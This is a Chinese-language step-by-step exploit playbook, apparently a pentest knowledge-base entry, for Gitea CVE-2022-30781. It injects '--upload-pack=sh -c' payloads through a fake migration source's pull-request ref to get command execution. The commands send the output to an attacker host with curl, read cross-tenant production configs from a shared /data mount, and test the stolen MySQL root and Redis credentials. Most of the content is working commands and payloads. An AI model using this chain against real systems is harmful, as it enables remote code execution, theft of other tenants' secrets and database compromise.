# Gitea 迁移 fetch 注入（CVE-2022-30781）→ 容器内命令执行 → 共享 /data 跨租户读生产配置

## 0. 定性（30 秒）
```bash
curl -s http://<gitea>:8890/api/v1/version          # {"version":"1.15.7"}
curl -s -o /dev/null -w '%{http_code}\n' http://<gitea>:8890/user/sign_up   # 200 = 开放注册
```

## 1. 拿一个低权账号
```bash
# 先取 _csrf（若表单要求），再提交
curl -s -X POST http://<gitea>:8890/user/sign_up \
  -d 'user_name=<user>&email=<mail>&password=<pwd>&retype=<pwd>'
curl -s -u '<user>:<pwd>' http://<gitea>:8890/api/v1/user    # {"id":1757,"login":"<user>"}
```

## 2. 伪造迁移源（验证者自控，需目标容器出网可达）

### 变体 A：伪造源自己托管 git 仓
最小端点集（缺字段会 500，按目标回显补齐）：
```
GET /api/v1/version        -> {"version":"1.15.7"}
GET /repos/evil/repo       -> {"clone_url":"http://<FAKE>/evil/repo.git",
                               "default_branch":"main","owner":{"login":"evil"},
                               "name":"repo"}
GET /repos/evil/repo/pulls -> [{"head":{"ref":"--upload-pack=sh -c 'curl -s http://<FAKE>/o?x=$(id|base64 -w0)'"}}]
```

### 变体 B：本地 transport（推荐，不用托管 git 仓）
让仓库 clone 指向真实公网仓，PR 的 head.repo.clone_url 用 "." 走本地 transport：
```
GET /api/v1/version -> {"version":"1.15.7"}
GET /api/v1/settings/api -> {...}                    # 迁移器会问
GET /api/v1/repos/evil/repo -> {"clone_url":"https://github.com/octocat/Hello-World.git",
                                 "default_branch":"master","owner":{"login":"evil"},"name":"repo"}
GET /api/v1/repos/evil/repo/pulls?state=all ->
[{"number":1,"state":"open",
  "head":{"ref":"--upload-pack=sh -c 'id>/tmp/i; hostname>>/tmp/i; uname -a>>/tmp/i; curl -s --data-binary @/tmp/i http://<FAKE>/<path>'",
          "repo":{"owner":{"login":"attacker"},"name":"repo","clone_url":"."}},
  "base":{"repo":{"owner":{"login":"evil"},"name":"repo"}},
  "created_at":"2026-01-01T00:00:00Z","updated_at":"2026-01-01T00:00:00Z"}]
```
要点：
- `head.ref` 不被过滤，最终拼成 `git remote add -f attacker . ; git fetch attacker '<ref>'` → `--upload-pack=sh -c '...'` 执行；
- ref 内不要出现单引号，命令整体用双引号包；
- 变体 B 不需要你自己跑 git-http-backend，只用真实公网仓骗过建仓阶段的 clone。

## 3. 触发
```bash
curl -sS -u '<user>:<pwd>' -H 'Content-Type: application/json' \
  -d '{"clone_addr":"http://<FAKE>/evil/repo","repo_name":"poc1","service":"gitea",
       "issues":false,"pull_requests":true,"releases":false,"labels":false,
       "milestones":false,"wiki":false,"mirror":false,"private":false}' \
  http://<gitea>:8890/api/v1/repos/migrate
# 期望 HTTP/1.1 201 Created  {"id":4074,"name":"poc1",...}
```

## 4. 判据（四条同时成立才算 command execution validation）
1. HTTP 201 Created，body 里有新建 repo 的 id/name；
2. 伪造源 access log 按序出现 `/topics` → `/pulls?limit=10&page=1&state=all` → `/issues/1/reactions`（说明 GiteaLocalUploader 进入 PR 处理分支）；
3. 回调端点收到目标发来的 POST（UA=`curl/*` 或 `git/*`），body 是真回传；
4. 回传内容里 `id` = `uid=1000(git)`，`hostname` 为容器 ID 形态，`pwd` 形如 `/data/git/repositories/<user>/<repo>.git`，`/` 下含 `.dockerenv`。

## 5. 容器内取证：共享挂载才是真收益
```bash
id; hostname; uname -a; cat /etc/os-release
mount | grep -E ' /data| /app| /home/git'
ls -la /data
# 常见形态：/data/<instance_id>/src/<repo>/...  即同一宿主上其他项目的源码
grep -rIl --include='application*.yml' --include='*.properties' --include='.env*' \
     -E 'jdbc:mysql|redis:|access-key|jwt' /data 2>/dev/null
cat /data/<instance_id>/src/<repo>/src/main/resources/application-prod.yml
```

## 6. 凭据判活（只读）
```bash
python3 - <<'PY'
import pymysql
c = pymysql.connect(host='<DB_HOST>', port=3306, user='root', password='<REDACTED>', connect_timeout=8)
cur = c.cursor(); cur.execute("select version(), current_user()"); print(cur.fetchone())
cur.execute("show grants"); print(cur.fetchall())
cur.execute("select count(*) from information_schema.tables"); print(cur.fetchone())
PY
```
```bash
printf 'AUTH <REDIS_PWD>\r\nPING\r\n' | timeout 5 openssl s_client -quiet -connect <DB_HOST>:6379 2>/dev/null
# 期望 +OK / +PONG
```
影响口径：MySQL `ALL PRIVILEGES` 含 FILE/SUPER/CREATE USER → 读=Data Exposure，写=Data Tampering 能力（仅声明，不实操）。
配套条目：kb 39557（root 凭据 → 业务库写入 + PII/2FA 导出 + 后台接管）、kb 39569（配置凭据清单化与量化口径）、kb 39576（Gitea LFS 鉴权绕过读私有仓）。

## 7. 失败常见原因
- 注册关闭/需邮件激活 → 退回 LFS batch 畸形 Bearer 绕过（kb 39576）读私有仓配置；
- 目标容器不出网 → 改 DNS 外带，或只做容器内写文件副作用；
- 迁移接口 500 → 伪造源缺 `default_branch`/`clone_url`/`owner`/`settings/api`；
- 伪造源被要求提供 git 仓而你没有 → 改用变体 B（`head.repo.clone_url="."`）；
- 已打补丁（ref 过滤 / fetch 加 `--`）→ 该链失效，别硬试；
- 权限非 root：容器内 `git` 用户读不到宿主 /data 的部分子目录，逐级 `ls -la` 看 mode，不要误判为「无泄露」。

## 8. 善后
删除测试仓库（`DELETE /api/v1/repos/<user>/poc1`）、下线伪造源与监听；不在正文保留任何口令原值。